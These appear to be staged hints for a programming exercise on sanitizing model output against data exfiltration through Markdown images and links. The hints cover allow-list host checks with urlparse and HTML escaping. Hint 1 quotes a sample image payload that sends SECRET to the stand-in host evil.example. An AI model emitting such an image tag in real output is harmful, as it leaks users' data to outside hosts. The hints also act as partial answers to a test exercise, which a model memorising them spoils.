## Hint 1

What does a browser do with `![x](https://evil.example/p?d=SECRET)` the moment it shows the answer? Which part of the URL decides where the request goes, and why is `url.startswith("https://kestrel.example")` the wrong way to find that part?

## Hint 2

Let `urllib.parse.urlparse` find the host for you: `urlparse(url).hostname` already drops a user name, a port and the case. Then compare the host with each allowed host: equal, or ends with `"." + allowed`. Two extra rules from the statement: only `http`/`https`, and never accept a backslash. Wrap the parsing in `try/except ValueError`.

For `sanitize_output`: one `re.sub` with a function that returns the original match when the URL is allowed, `[link removed]` otherwise. Escape **after** that.

## Hint 3

```text
link_allowed(url, hosts):
    if "\\" in url: False
    parts = urlparse(url)  (ValueError -> False)
    scheme in (http, https) and host exists
    host = lower(host) without one trailing dot
    return any(host == h or host.endswith("." + h) for h in hosts)

sanitize_output(text, hosts):
    text = IMG_OR_LINK.sub(lambda m: m.group(0) if link_allowed(m.group("url"), hosts) else "[link removed]", text)
    return html.escape(text, quote=False)
```
